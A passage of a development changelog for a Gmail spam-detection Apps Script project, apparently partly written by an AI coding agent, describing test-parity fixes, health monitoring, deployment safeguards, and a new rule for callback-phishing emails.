`Object.keys({})` — an empty list. Everything downstream iterates that list, so
the suite compared **zero** signals across all 81 fixtures and printed:

    ✅ all 0 JS signals have a Python counterpart
    ✅ 81 fixtures agree on all 0 signals and the verdict

A green run that asserted nothing, on the check that guards every detection
change in this repo. The bridge now exits non-zero if the probe does not return
a signals object, and Python asserts the count is exactly 11 — which also
catches the list silently shrinking. Proven by pointing the probe at a
whitelisted domain.

**`_degraded` was computed and never read.** The bridge has always emitted it;
`run_parity_tests` never looked. It is true when a signal threw and was skipped,
meaning the verdict was reached on less evidence than intended, and no fixture
is supposed to do that. Now asserted false per fixture. Proven by making Signal
1a throw: 172 failures across 81 fixtures.

**`Debug.gs` had drifted a second time.** It listed ten of eleven signals —
`callbackPhishing` was missing, so a Rule 9 verdict printed "SPAM" with every
listed signal false. That is exactly the bug the comment three lines above it
records happening to `serviceImpersonation` in v6.38.0: the comment was added,
the pattern that caused it was not changed, and it recurred. Replaced the
hand-written list with `Object.keys(signals)`, which cannot drift.

No detection behaviour changes; `Debug.gs` is a manual tool and is not on the
delete path.

These came out of a three-way review of a proposed `collectSignals()`
decomposition. The refactor was not done — see `docs/BACKLOG.md`.

---

## v6.63.0

**The Apps Script sources moved into `src/`, and a near-miss worth recording.**

Root held 29 files, 21 of them `.gs`. The sources plus `appsscript.json` now
live in `src/`, which is clasp's `rootDir`; root is 7 files. clasp strips the
prefix, so the deployed names are unchanged.

**No behaviour change — the version bump exists to make the deploy falsifiable.**
This move preserves every deployed file name *and*, without a bump, the version
string. A push that silently did nothing would still satisfy the deployed-file
assertion and `prod_health.py`'s version match, leaving the fail-open pre-push
guard as the only check able to notice. Bumping gives `validate` something that
can actually fail.

**The near-miss.** The first version of this change wrote `.claspignore` entries
as `!src/Config.gs`. clasp crawls `rootDir` with `fdir().withRelativePaths()`
and runs micromatch against the crawl's *relative* names before it ever builds a
repo path, so those entries matched nothing; with `*.gs` denied, `clasp push
--force` would have pushed zero files. `filePushOrder` uses the opposite
convention — it is compared against `localPath`, which is repo-relative. Two
conventions, one directory apart, and reasoning from the wrong one is how the
deployed detector nearly got replaced with nothing.

Guards added, each proven by injection:
  - `.claspignore` entries must be rootDir-relative, and no line may carry the
    rootDir prefix or trailing whitespace. clasp does not trim, so `!Config.gs `
    is a pattern matching nothing — and a PARTIAL whitelist is the destructive
    case, because `updateContent` deletes every source it did not receive.
  - `rootDir` must hold nothing but the manifest files and `appsscript.json`.
    Deny patterns cannot close this: clasp lowercases the extension before
    matching types, so `Config.GS` is SERVER_JS and `page.HTML` is HTML, while
    micromatch is case-sensitive and `*.gs` / `*.html` miss both.
  - `sources.json` owns `rootDir`, validated for shape, and both readers expose
    `claspRelative()` so the rootDir-relative rule has one derivation.

The published install instructions said `clasp create --type standalone`, which
defaults `rootDir` to `.` — with this layout that pushes `appsscript.json`
alone, deleting every `.gs` from the project. Now passes `--rootDir src`.

---

## Repository layout: SpamDetector.gs split into 21 files

**No version bump, and no behaviour change — deliberately.**

`SpamDetector.gs` had reached 5,574 lines. It is now 21 files listed in
`sources.json`: `Config.gs`, `Clickbait.gs`, `Patterns.gs`, `Inbox.gs`,
`SpamFolder.gs`, `Cleanup.gs`, `Thread.gs`, `Signals.gs`, `Verdict.gs`,
`Disposition.gs`, `Labels.gs`, `Text.gs`, `LinkGraph.gs`, `Log.gs`, `Setup.gs`,
`Domains.gs`, `State.gs`, `Maintenance.gs`, `Intelligence.gs`, `Flush.gs`,
`Debug.gs`.

Apps Script has no module system: every `.gs` is concatenated into one global
scope. So this is a file move and nothing else — every function stays a global
with the same name, and no call site changed.

**The split is byte-exact, and that is checkable.** Cutting only at top-level
declaration boundaries, never reordering, means concatenating the files in
manifest order reproduces the pre-split source exactly:

    cat Config.gs Clickbait.gs ... Debug.gs | shasum -a 256
    aaeda257da842726c21425f5bf00aa5639bc72e5d9aac0a166123fb9c5ae23d8   # identical

`concatSource()` therefore joins with `''` rather than `'\n'`, and every source
file is required to end with a newline so nothing can weld onto the next.

The version markers are untouched, so the **program** is byte-identical to what
was already live. Be precise about what that does and does not claim: the
concatenation our own readers build is provably identical, and the deployed
*artifact* goes from one remote file to 21. Apps Script's own inter-file joining
is neither controlled nor observable from here, so this is not a licence to skip
verification on a later change.

To re-check the claim at any point, from git alone — `d520898` is the last
commit that contained the file:

    git show d520898:SpamDetector.gs | shasum -a 256
    aaeda257da842726c21425f5bf00aa5639bc72e5d9aac0a166123fb9c5ae23d8

`Signals.gs` is 529 lines, the only file over 500 — of which `collectSignals()`
is a single 503-line function. Splitting that function is a code change, not a
file move, and is deliberately out of scope here.

---

## v6.62.0

**The Spam folder is now readable from outside Apps Script.**

The Spam folder was the one place this detector acts that nothing outside Apps
Script could see. The Sheet records what the detector *did* — deleted,
quarantined — so a message sitting in Spam waiting out `gmailSpamGraceDays`
appeared nowhere at all. Asking "will the script delete that one, and when?"
meant opening Gmail and reasoning about `reviewGmailSpam()` by hand.

It is not merely undocumented, it is unreachable: Gmail API clients exclude
`SPAM` from search by default, so `in:spam` returns nothing to an external
token even when the token is otherwise fine. The script itself is the only
thing that can already see the folder, so it is the thing that has to publish
it.

`writeSpamFolderSnapshot()` writes a **"Spam Folder"** tab: one row per thread
currently in the folder, with the verdict this detector will apply and the
signals behind it — `DELETE_GMAIL_SPAM_CONFIRMED`, `AWAITING_GRACE` with the
exact `DeleteDueAt`, `KEEP_WHITELISTED`, `PENDING_REVIEW`, `DELETE_AGED`,
`BLOCKED_NO_ARCHIVE`.

A **gauge, not a log**, exactly like the `Health` tab: cleared and rewritten
each cycle, because it answers "what is in the folder right now". An
append-only version would add a duplicate block per cycle for mail that has not
changed. The permanent record of what was actually deleted already lives in the
Raw Log.

**It costs no extra Gmail reads per message.** Verdicts come from
`_spamFolderVerdicts`, which `reviewGmailSpam()` Phase 1 now populates as it
goes — it has already paid for `collectSignals()` on those messages.
Recomputing them in the snapshot would have meant a second `getRawContent()`
each, which is the bill this file keeps refusing to pay. The whole function is
two bounded searches and one batched `getMessagesForThreads()`; the "Reviewed"
column comes from the second search rather than N per-thread `getLabels()`
calls for the same reason. Bounded at 100 threads, and the tab says so
explicitly when it truncates, so a partial view can never be misread as an
empty folder.

Never throws. A diagnostic tab must not be able to break the run it reports on.

---

## v6.61.0

**Backlog 1.3: signals no longer fail open, and a message that was never judged
is no longer permanently exempted.**

Two separate defects, one root cause.

**1. One throw discarded eight signals.** Signals 5 and 7 were individually
wrapped in `try/catch`; 1a, 1b, 1c, 2, 2b–2d, 3, 4, 6, 8 and 9 were not. A
single throw skipped every remaining signal and `analyzeMessage()`'s catch-all
returned `{isSpam: false}`.

All twelve are now wrapped individually — a failing signal contributes nothing
and the rest still run. Three variables genuinely crossed block boundaries
(`textToCheck`, `atIdx`, `isFreeMail`), so they are hoisted: a `const` declared
inside a `try` is invisible to the next block.

The pre-existing catches on Signals 5 and 7 now increment the skip counter too.
Leaving them uncounted meant a genuinely degraded verdict reported itself as
complete — found by a test that asserted `_degraded` and failed.

**2. The permanent exemption.** This was the more serious half. A throw made
`analyzeMessage()` return `{isSpam: false}`, indistinguishable from a real clean
verdict, and `processInbox()` then applied `SpamChecked` — which removes the
thread from the search query **for good**. Malformed MIME that makes
`getRawContent()` throw was a permanent detector exemption an attacker could
trigger deliberately.

Now `analyzeMessage()` reports `unevaluated`, and a message that was not judged
is flagged for review but **not** marked processed, so the next run tries again.
Two cases are deliberately different:

| Reason | Retried? | Why |
|---|---|---|
| `'size'` (over the 5MB cap) | No — marked processed immediately | Permanent property of the message; re-fetching forever costs quota and changes nothing |
| `'error'` (a throw) | Once | May be transient; bounded by the review label so undecodable mail cannot become an unbounded re-fetch loop — the failure mode that cost 11,500 reads/day in v6.50.1 |

A clean verdict reached with a signal missing is also reported as unevaluated.
Spam is still acted on: missing signals can only cause a **miss**, never a false
positive.

New `threadHasLabel()` is the retry counter — a label rather than a Script
Property because it is per-thread, survives executions, needs no cleanup and is
visible in Gmail. It fails **closed**: if labels cannot be read it claims
"already retried", ending the loop rather than granting one every run.

`_degraded` is meta rather than a detection signal, hence the underscore, which
the parity bridge filters — it has no Python counterpart by design. It surfaces
as `DEGRADED` in the Sheet's signals column, so a degraded verdict is visible in
the log rather than only in a transcript nobody reads.

**Detection behaviour is unchanged**, which the parity phase proves: all 81
fixtures still agree with the Python mirror on every signal and verdict across
this refactor of the most important function in the file. 14 new assertions;
158 total in the disposition suite.

---

## v6.60.3

Docs-only cleanup from a review pass. No code change.

**Half the list-management API was undocumented.** `addToWhitelist`,
`viewWhitelist` and `removeFromWhitelist` were in the README; their three
blacklist counterparts were not, despite existing and working. Added, with a
note that source-level `DEFAULT_DOMAINS` entries are merged at runtime and need
no refresh call — the thing people used to get wrong.

**`docs/BACKLOG.md` 2.2 was stale.** "Port the corpus harness to Node, delete
the Python mirror" existed because mirror drift was *silent*. v6.60.0 closed
that, so the item is downgraded from a correctness hazard to a maintenance
preference, with an explicit "do this only if" condition instead of an implied
should.

**New backlog item 2.6: `cleanseInbox()` is an undocumented destructive entry
point.** Found by auditing for functions with no call sites. It deletes Rule-1
matches across up to 500 inbox threads and is mentioned nowhere a user would
look, so the person most likely to run it is the one least likely to know what
it does. Recorded rather than acted on, because deleting it is a behaviour
change and this release is docs-only — but deleting is probably right, on the
same reasoning that removed `purgeAllSpamNow()` in v6.60.1.

---

## v6.60.2

Document the trigger interval that is actually running: **10 minutes**.

The README, the published site, the source header and the setup instructions all
said "every 1 minute". Production has been on a 10-minute interval — found by
reading the health-marker timestamps (21:28:06, 21:38:13, 21:48:06, 21:58:06),
not from anything in the code, because the trigger is created in the Apps Script
UI and nothing here could observe it.

Ten minutes is the intended cadence, so the docs move to match reality rather
than the reverse. Updated: the source header, `processInbox()`'s contract,
`setup()`'s printed instructions, the README (setup step, "Done!", the
troubleshooting check and the latency note), and `docs/index.html` (meta
description, hero, how-it-works, setup).

Two comment blocks carried arithmetic computed for a 1-minute trigger and are
now corrected rather than deleted, because the numbers are the reason the guards
exist:

- `runPeriodicMaintenance()` — the read-quota table gains the real row
  (~1,000 reads/day at 10 minutes, against ~10,000 at one minute). The
  5-minute maintenance gate now rarely binds; it is kept deliberately, because
  the interval is a UI setting that can change back without anything in this
  code noticing.
- `writeHealthRow()` — an appended row would be ~144/day at this interval
  rather than 1,440, and the staleness threshold is stated as what it actually
  is: interval plus health throttle, about 15 minutes.

No behaviour change. The latency note is now honest: spam is removed within one
trigger interval, not "near real-time".

---

## v6.60.1

Delete three functions nothing called.

`setupTrigger()`, `reviewSpamFolderNow()` and `purgeAllSpamNow()` were all
manual editor entry points, wired to nothing, and never once invoked. They were
added on my own initiative rather than asked for.

`purgeAllSpamNow()` is the one worth naming: a one-click function that
permanently deleted up to 1,000 messages, **including Gmail-classified mail this
script never evaluated**, with no preview. `docs/BACKLOG.md` 2.5 proposed adding
a `DRY_RUN` flag to make it safer. Deleting unused code that can destroy mail is
the better answer, so that item is closed as moot rather than done.

Also removed: the Tier-3 nit about it duplicating `destroySpam()`'s paging loop,
and the stale references in the README, the workflow's failure hint, and a
source comment that told the reader to run a function that no longer exists.
The trigger is once again created in the Apps Script UI, as the README
documents.

Net: 84 fewer lines of source, no behaviour change. Nothing in the detection,
disposition, logging or health paths is touched — full suite green, and
`clasp status` still pushes exactly `appsscript.json` + `SpamDetector.gs`.

---

## v6.60.0

**The Python mirror can no longer drift from the JavaScript without CI failing.**

`tests/test_spam_detector.py` hand-mirrors the detection logic in Python. Option
B keeps the pattern *constants* honest by parsing them out of `SpamDetector.gs`,
but the *logic* is written twice — so a fix applied to the `.gs` and not to the
mirror passed every test in the file. That already happened once, and was caught
only because someone happened to add a scam fixture.

The previous mitigation was hand-copied "parity tables" in this suite and in
`tests/test_link_graph.js`. Same flaw one level up: a human has to remember to
update both.

New **Phase 7** compares the implementations mechanically. Python owns the
inputs — it already parses the `.eml` files, so there is no second `.eml` parser
to drift — and pipes them to `tests/parity_signals.js`, which runs them through
the genuine `collectSignals()`, `makeVerdict()` and `getRuleFromSignals()`.
Python then asserts both sides agree signal-by-signal, and on the verdict, for
every fixture.

Two guards, both verified by deliberately introducing the fault:

| Fault injected | Result |
|---|---|
| Flipped `callback_phishing` in the Python mirror | ❌ exit 1, naming the fixture, the signal, and both values |
| Added an unmirrored `someNewSignal` to the `.gs` | ❌ exit 1, naming the missing Python key |

Current state: **81 fixtures agree on all 11 signals and the verdict.**

It extends itself, which is the point — every new `.eml` becomes a parity case
and every new signal is compared automatically, so this does not decay the way
the hand-maintained tables did.

One bug caught while wiring it: the failure was assigned to `all_passed`, a name
that does not exist in `main()` (the real variable is `all_good`), so a parity
failure would have printed and still exited 0. Verified by injection rather than
by reading, which is the only reason it was found.

---

## v6.59.2

Remove the scheduled health workflow. It was not asked for.

The request was to run `prod_health.py` in CI on deploy. v6.59.0 delivered that
as `verify-prod` and also added `.github/workflows/health.yml` on a 30-minute
cron, on my own initiative — roughly 48 extra CI runs a day, and a second place
to keep in sync, for a requirement nobody stated.

The reasoning behind it was not wrong: a deploy-time check cannot see a trigger
that dies at 3am. But that is an argument for proposing the idea, not for
shipping it unasked. Scope belongs to whoever is asking.

`verify-prod` stays exactly as it is, including the 15-minute poll window sized
for the observed 10-minute trigger interval. If the standing check is wanted
later, this entry is the record of what it was and why it existed.

---

## v6.59.1

**The new CI job failed on its first run, and it was right to.**

`verify-prod` polled for 6 minutes and never saw the new version. The marker
timestamps explain why: 21:28:06, 21:38:13, 21:48:06, 21:58:06 — **exactly ten
minutes apart**, with a five-minute health throttle. The live trigger is on a
**10-minute interval**, not the 1-minute one the README documents and v6.40.0's
performance work was tuned for.

Nothing in the codebase could have detected this, because nothing in the
codebase created the trigger — it was made by hand in the Apps Script UI, where
"every 10 minutes" is one dropdown entry away from "every 1 minute". The health
marker is what made it visible at all.

A 10-minute interval is not broken, but it is not what is documented, and it
means up to 10 minutes of spam sitting in the inbox instead of one.

- New **`setupTrigger()`** makes the interval a property of the source rather
  than a dropdown someone picked once. Idempotent — it removes existing
  `processInbox` triggers first, since each duplicate would be a full extra
  execution against the same quota. Run it from the editor.
- `verify-prod` now polls 20 × 45s (15 min), because the budget has to cover
  the trigger interval plus margin.
- The scheduled check allows a 25-minute marker age: trigger interval (10) +
  health throttle (5) + margin. A healthy marker can legitimately be 15 minutes
  old, and a check that false-alarms is a check that gets muted.

---

## v6.59.0

**Prod health is now checked by CI — on every deploy, and every 30 minutes.**

Two jobs, because they catch different failures:

- **`verify-prod`** (deploy pipeline, after `validate`). `validate` proves the
  new source is *live*; it does not prove the script still *runs*. A deploy can
  leave syntactically valid code that throws on every trigger, and nothing
  downstream would notice — a broken detector writes no Sheet rows, which is
  indistinguishable from a quiet mailbox. It cannot prevent a bad deploy, since
  the push already happened; it is detection tied to the change that caused it.
  Runs in parallel with `tag`, because tagging is bookkeeping and should not be
  blocked by a runtime problem.
- **`.github/workflows/health.yml`** (cron, every 30 min). Most ways this
  detector dies have nothing to do with a deploy: the trigger stops firing, the
  daily Gmail quota is exhausted, the OAuth grant is revoked, a permission
  changes. **The failure that motivated all of this was exactly that shape** —
  six obvious spam messages sat in the folder across two releases, nothing was
  broken at deploy time, and nothing told anyone afterwards. A deploy-time-only
  check would have missed it entirely.

**A version change now bypasses the health throttle.** Without this the
5-minute quiet-run interval held the *previous* version's health signal after a
deploy, so `verify-prod` would read the old version and fail on staleness rather
than on a defect. A flaky check is one that gets ignored. The first run on new
code is also the run most worth reporting, so it writes immediately and
`LAST_HEALTH_VERSION` makes it fire exactly once.

`verify-prod` still polls (8 × 45s) because the marker only updates when the
trigger next fires, and the scheduled job allows a 12-minute marker age, which
tolerates a couple of missed executions plus the throttle.

`prod_health.py`'s credential parsing now matches the deploy workflow's
tolerance — clasp@3.x `tokens.default`, older `token`, flat, and
`oauth2ClientSettings` nesting. CI runs it against the `CLASP_TOKEN` secret
rather than a local login, and those do not agree.

Three new assertions cover the version-change bypass, that it fires only once,
and that ordinary quiet runs stay throttled.

---

## v6.58.3

**The health check no longer needs a hand-crafted OAuth token.**

v6.58.0 put health in a `Health` tab and `scripts/prod_health.py` read it via
the Sheets API — which required minting an access token and passing it in
`GOOGLE_OAUTH_ACCESS_TOKEN`. Requiring a human to hand-craft a token before they
can ask "is it running?" is not a health check. The Sheets API is not even
enabled for clasp's OAuth client, so the credentials already on the machine
could never have worked.

Producing the signal was never the hard part; reading it was. Every channel
Apps Script offers is closed to the credentials that exist:

| Channel | Why it cannot be read |
|---|---|
| `Logger.log` (transcript) | Apps Script API needs the `script.processes` scope → 403 |
| `console.*` (Cloud Logging) | goes to the script's *default* GCP project; the one in `.clasp.json` has never received an entry |
| `Health` tab (Sheets API) | not enabled for clasp's OAuth client; needs a separate token |

Drive **metadata**, though, is readable with exactly what `clasp login` writes to
`~/.clasprc.json` — and a file name is metadata. So `updateHealthMarker()` keeps
one marker file and renames it each run:

```
SpamDetector_health_OK_v6.58.3_2026-09-17T21:38:13.367Z
```

One file, renamed in place, id kept in Script Properties so copies never
accumulate; content stays empty. `prod_health.py` now takes no arguments and no
token — it refreshes the clasp credential itself, reads the name, and checks
liveness, deployed version and status.

The marker is also written **before** the Sheet, and independent of it. It was
behind the `SPAM_LOG_SHEET_ID` guard, so a missing or broken spreadsheet took
the machine-readable signal down with it — exactly backwards, since a
misconfigured Sheet is when you most need to be told.

The `Health` tab stays as the human-readable surface. Eight new assertions cover
marker creation, the name format, rename-not-recreate, recreation after
deletion, `THREW` appearing in the name, and an unwritable Drive not breaking
the run.

---

## v6.58.2

Header and gauge are now written together, in one call.

v6.58.0 wrote the Health header only when creating the tab. v6.58.1 then added
a `LastError` column, so an already-created tab kept its 7-column header while
row 2 received 8 values — `LastError` sat in an unlabelled column H. Verified
in prod: the live tab showed exactly that.

Writing both rows every time costs the same single `setValues` call and makes
the tab self-healing the next time this schema changes.

Also corrects the record from v6.58.1: the Health tab **was** being written by
v6.58.0. It first appeared at 21:28 UTC with status OK, after the reads that had
reported it missing — those were simply too early. v6.58.1's `finally`
placement remains correct and necessary on its own merits (a run that throws
must still report), but it was not fixing a write that had failed.

---

## v6.58.1

**The heartbeat could not report the failure it existed to report.**

v6.58.0 put `logRunHeartbeat()` at the end of `processInbox()`'s `try`. So it
only ran when the run *succeeded*. A run that threw wrote no health row at all —
indistinguishable from a trigger that never fired, which is exactly the blind
spot the heartbeat was added to close. The same bug one level down: the failure
mode a health signal most needs to report is the one that skips the signal.

Found while verifying v6.58.0 in production: no Health tab appeared after
several trigger cycles, and with the heartbeat inside the `try` there was no way
to tell "not running" from "throwing every run".

- The heartbeat now lives in `finally`, so it reports on success, on throw, and
  on the Gmail-quota `return` inside the `catch` (which also jumps to `finally`).
- Counters and `auditFindings` moved to function scope, since `finally` reads them.
- New `THREW` status, which outranks every other — a run that did not complete
  has partial counters and must not read as clean.
- New `LastError` column carries the exception text, escaped and truncated.
- A thrown run bypasses the quiet-run throttle.
- It runs before `releaseLock()`, so the write completes while this execution
  still holds the lock and cannot interleave with the next trigger's row.

Four new assertions cover the THREW status, the recorded error text, THREW
outranking clean counters, and bypassing the throttle.

---

## v6.58.0

**v6.57.0's heartbeat went somewhere unreadable. This puts it where it can be read.**

I shipped console.error/console.log as the queryable prod signal and then
checked: Cloud Logging returned **zero entries**. Apps Script routes console.*
to the GCP project attached to the script, and this script uses the auto-created
default project — the project named in `.clasp.json` has never received a single
log entry. Attaching a standard GCP project is a manual console procedure with
an OAuth consent screen, not something a deploy can do.

So the v6.57.0 claim was wrong in the way that matters: the signal existed and
nothing could read it. Same category as the bug it was meant to catch.

`writeHealthRow()` writes to a **Health** tab in the log spreadsheet already in
use — configured, already written to, readable with credentials that exist.

- **One row, overwritten.** A gauge, not a log. At one run per minute an
  appended row would add 1,440 rows a day to a spreadsheet whose whole purpose
  is the detection log. **Staleness is the signal**: if `LastRunAt` is older
  than a few minutes, the detector is not running.
- **Columns:** `LastRunAt, Version, Status, Processed, SpamActioned, RunErrors,
  AuditFindings`. `Status` is `OK`, `ERRORS`, or `AUDIT_FINDINGS`.
- **Throttled.** A quiet run rewrites at most every 5 minutes, so the common
  case costs no Sheets call. Anything eventful — work done, an error, an audit
  finding — writes immediately and bypasses the throttle.
- Wrapped so an unwritable Sheet cannot break the run it reports on.

`scripts/prod_health.py` reads it back and exits non-zero on a stale run, a
version mismatch, or a non-OK status, so cron or CI can gate on it. The Health
tab is also two columns of plain text, so it answers the question by eye.

`console.error` from v6.57.0 is retained — harmless, and correct the day a
standard GCP project does get attached.

Seven new assertions cover tab creation, the gauge row, status mapping, the
throttle, findings bypassing it, and an unwritable Sheet not throwing.

---

## v6.57.0

**Prod health is now answerable from outside Apps Script.**

v6.56.0 added a self-audit, and verifying it exposed a worse gap: there was no
way to ask "did the last run succeed?" at all.

`logInfo`/`logError` wrote only via `Logger.log`, which lands in the Apps Script
execution transcript. That transcript is not merely the place nobody reads — it
is unreachable by anything holding this project's credentials. The Apps Script
API needs the `script.processes` scope, which the deploy credential does not
have (confirmed: 403 `ACCESS_TOKEN_SCOPE_INSUFFICIENT`), and a Cloud Logging
query over the attached GCP project returned **zero** entries because
`Logger.log` does not go there.

The practical consequence: **a clean run and a script that crashed on its first
line look identical from outside.** Both write no Sheet rows and no readable
log. The v6.56.0 audit could not have reported a crash that prevented it from
running, and "no audit rows" was being read as health when it is equally
consistent with total failure.

Two changes:

- `logError` now also calls `console.error`, which does reach Cloud Logging,
  where it is queryable and alertable. Errors only — routing every `logInfo`
  there would bury them under a per-minute trigger's routine chatter.
- New `logRunHeartbeat()` emits exactly one line per execution:
  `RUN v6.57.0 processed=N spam=N errors=N audit=clean|FINDINGS:N`. Emitted
  unconditionally, **including on empty-inbox runs**, because that is precisely
  what separates "nothing to do" from "never ran". One line per minute is
  trivial for Cloud Logging and cheap to query.

Both are wrapped so a missing or throwing `console` cannot break the run, and
`Logger.log` is retained alongside, so nothing is lost from the transcript.

Six new assertions cover error routing, the heartbeat's contents including the
running version and audit findings, and that a broken console does not throw.

---

## v6.56.0

**Production now tells on itself.**

Every disposition bug this project has shipped was invisible in production. The
code believed it had acted, nothing disagreed out loud, and the only way to find
out was for a human to open the Spam folder or read the Sheet and notice. Six
messages sat through two releases meant to remove them. A whitelisted keep was
filed as a detection failure. Every test was green throughout, because the tests
prove what the new code does — they never ask whether prod agrees.

`auditRunIntegrity()` runs at the end of every `processInbox()` and checks two
invariants. It costs **zero** Gmail API calls: it reads only tallies already
accumulated during the run.

1. **Log parity.** Every permanently deleted message has a Sheet row. Deletion
   is irreversible, so an unlogged delete destroys the only record that it ever
   happened — and "all spam must be logged" is a standing requirement, not a
   nicety. Violated whenever a delete path skips `accumulateLogEntry()`.

2. **Spam actioned.** Phase 2 left no aged, non-whitelisted mail behind. This is
   the "is the detector acting on the Spam folder at all?" check — the invariant
   whose violation went unnoticed for two releases. Mail phase 2 deliberately
   spares (whitelisted) is not a violation; mail it silently failed to resolve
   is.

Findings go to the **Sheet**, not only `logError`. A lesson already recorded
here is that `logError` reaches only the Apps Script transcript, which nobody
reads — so a silent failure stayed silent. The Sheet is the surface actually
looked at, so that is where a broken invariant belongs, as an `AUDIT_LOG_GAP` or
`AUDIT_SPAM_NOT_ACTIONED` row.

The audit is deliberately non-throwing and silent on healthy runs. An audit that
breaks the run it audits is worse than the bug it reports, and one that cries
wolf is one you learn to ignore.

Nine new assertions in `tests/test_disposition.js` cover both findings, the
healthy path, an idle run, deliberately spared whitelisted mail, and that a
failing audit cannot throw into the run.

---

## v6.55.1

Two nits from a review of v6.55.0, one of them live.

**`getRuleFromSignals(null)` described every null-signal disposition as a
"false negative".** That string lands in the Sheet's rule-description column, so
mail the detector had judged correctly *on purpose* was filed as a detection
failure. It is what made the whitelisted LinkedIn row read
"False negative — no rule triggered" for an invitation from an actual colleague.

Removing the whitelisted row in v6.55.0 hid one instance and left the cause: two
live callers still pass null — `GMAIL_SPAM_EXPIRED` (aged out on Gmail's verdict)
and `SPAM_MISSED_REFUSED_WHITELISTED` (a refusal) — and both are deliberate
dispositions. A real false negative is re-scored before logging, so it carries
signals and never reaches that branch; the label was wrong for 100% of actual
null cases. Now "Not rule-based — see log type", with an assertion.

**The published site was stale by two releases.** `docs/index.html` advertised
"Seven rules" and "Nine independent signals" with no Rule 8 and no Rule 9. Added
both rule rows and signal cards for the free-mail sender shape and callback-scam
anatomy. Counted prose that a new rule silently falsifies is now uncounted, so
the next release cannot make the page wrong by omission.

---

## v6.55.0

Two bugs the user found by reading the Sheet, both mine.

**1. LinkedIn invitations appeared as rows in the spam log.**

`reviewGmailSpam()` phase 1 wrote a `GMAIL_SPAM_KEPT_WHITELISTED` row for mail
it deliberately left alone. In a sheet whose other rows are all deletions, that
reads as "LinkedIn was flagged as spam" — the opposite of what happened.

It also duplicated without bound, and v6.54.0 is what made it do so. Whitelisted
mail is never deleted, so it stays in the Spam folder permanently; the new forced
re-review re-judges the whole folder on every version change. One fresh pair of
rows per deploy, for the same two invitations, forever. The same shape as the
quota leaks in v6.50.1 and v6.49.1: a per-deploy cost I introduced while fixing
something else.

Phase 2 already had this right — it counts spared whitelisted mail and writes no
row. Phase 1 now matches it. The `logInfo` line remains, which is where a
non-action belongs. The Sheet records what the detector DID.

**2. A Norton callback scam was classified as generic spam, and nothing in the
inbox path would have caught it at all.**

`raju47326yu@gmail.com` reached the Spam folder and was removed only because
Gmail had already judged it and Signal 8 corroborated. On its own merits the
detector scored it at zero:

- No links anywhere, so Signal 7 had nothing to compare.
- Direct-send through `smtp.gmail.com`, so Rules 1-3 had no bulk prerequisite.
- Subject "It has been updated to Invoice 73125625." — a flat statement, so no
  clickbait or fear pattern fired.
- Valid SPF, DKIM and DMARC, because gmail.com really did send it.

It was a fake Norton renewal: From display name set to the recipient's own name,
a plausible invoice ($145.91, a product key, a payment ID), and a support number
to call. **The scam works precisely because it has no link to inspect** — the
victim is moved to a phone call, where no email filter follows. Signals built to
read link graphs and marketing vocabulary cannot see it.

New **Signal 9 / Rule 9** detects the anatomy instead of the wording. All four
must hold: a free-mail sender, a named brand it provably isn't, billing
language, and a phone number. A four-way conjunction because no single part is
rare — real people invoice from Gmail, and real invoices carry phone numbers. It
is the combination with an impersonated brand that has no innocent reading.

Rule 9 **quarantines rather than deletes** (absent from `DESTRUCTIVE_RULES`,
which is an allowlist, so this is the default it falls into). The residual
false-positive class is someone forwarding a genuine receipt and adding a
callback number — unlikely, not absurd — and a fuzzy signal gets a recoverable
disposition. In the Spam folder it still deletes, because it counts toward
`hasCorroboratingSignal()` where Gmail has already judged the message. Logged as
`PHISHING_DETECTED`, not `SPAM_DETECTED`.

**Tests.** The real message is now `tests/scam_examples/Norton renewal callback
scam from freemail.eml` (scam corpus 4 → 5). 15 new Node assertions drive the
shipped `collectSignals()` with its verbatim content and assert the quarantine
routing; five of them remove one condition each, so every condition is proven
load-bearing rather than decorative.

Signal 9 is also mirrored in the Python harness, so the 22-file ham corpus
actually exercises it — without the mirror the new signal would have had no
false-positive coverage at all, which is the drift liability documented in
`docs/BACKLOG.md`. Supporting parser change: `_load_string_array` grew an
`allow_spaces` flag for phrase arrays like `'geek squad'`, relaxing only the
space rule while still failing on the newline and comma that actually indicate a
desynchronized parse.

`scripts/validate.py` now checks the README scam count too. It was unvalidated,
and it drifted from 4 to 5 in this very release with nothing to catch it.

---

## v6.54.0

**A fix that could not see the mail it was written for.**

Six obviously-bad messages sat in the Spam folder across two releases that were
supposed to remove them. v6.52.0 added Signal 8 (machine-generated free-mail
local part) specifically to catch `raju47326yu@gmail.com`, shipped green, and
changed nothing about the folder.

The cause was a label, not a rule. v6.50.1 started stamping left-alone
Spam-folder mail with `processedLabel` to stop a re-fetch loop that was costing
11,500 reads/day. Correct on its own. But phase 1's query excludes
`-label:SpamChecked`, so once a message has been judged by *any* version it is
permanently invisible to every later version. Those six were reviewed and marked
by the old agree-then-delete logic, which found no agreement. Signal 8 never got
a look at them.

That is the same class of bug as the one at the top of `docs/BACKLOG.md`: the
instance was fixed and the class was not. "Reviewed" was recorded as a permanent
fact about the message when it is really a fact about *the logic that reviewed
it* — so improving the logic has to invalidate it.

`reviewGmailSpam(forceFullReview)` now drops that exclusion when
`SCRIPT_VERSION` changes, reusing the version-change mechanism
`recheckRecentSpamChecked()` already applies to the inbox: when detection logic
changes, re-examine what you previously decided. One bounded pass per deploy
(`REVIEW_LIMIT` 20), not a standing loop, so the quota leak v6.50.1 closed stays
closed.

A forced pass widens only *which* messages are judged, never what a verdict
means — whitelisted senders are still kept, uncorroborated mail still waits out
the grace period, and deletion is still gated on a successful archive. Five new
assertions in `tests/test_disposition.js` cover both query shapes, the delete of
previously-dismissed spam, and whitelist survival under a forced pass.

Also adds `reviewSpamFolderNow()` — the same pass on demand from the editor, for
acting on the folder without waiting for a version bump or the next cycle.

---

## v6.53.0

`checkFalseNegatives()` refuses to delete whitelisted mail, and two bugs found
while fixing it.

**The hazard.** This path deletes everything carrying the user-applied
`SpamMissed` label with no whitelist check. That is sound for one deliberate
click and unsound for a mis-click: labelling forty threads in Gmail is two
keystrokes, and every one of them was permanently deleted. Found while
investigating a suspicion that the detector was eating LinkedIn mail — it was
not, but driving the real code with a stubbed runtime surfaced this. Confirmed
against `git show HEAD:SpamDetector.gs`: the old code issued
`batchDelete(["mSM_WL"])` on a whitelisted LinkedIn message and logged it
`FALSE_NEGATIVE`. Four of the new assertions fail on the previous commit, so
they are regression tests rather than mirrors of the implementation.

A whitelisted sender is the user's own standing instruction that the mail is
wanted. Two instructions conflict, so the non-destructive one wins: log it,
swap the label, say why, touch nothing.

**Checked across the whole thread, not just `messages[0]`.** `markAsSpam()`'s
fallback when the Advanced Gmail Service is unavailable is
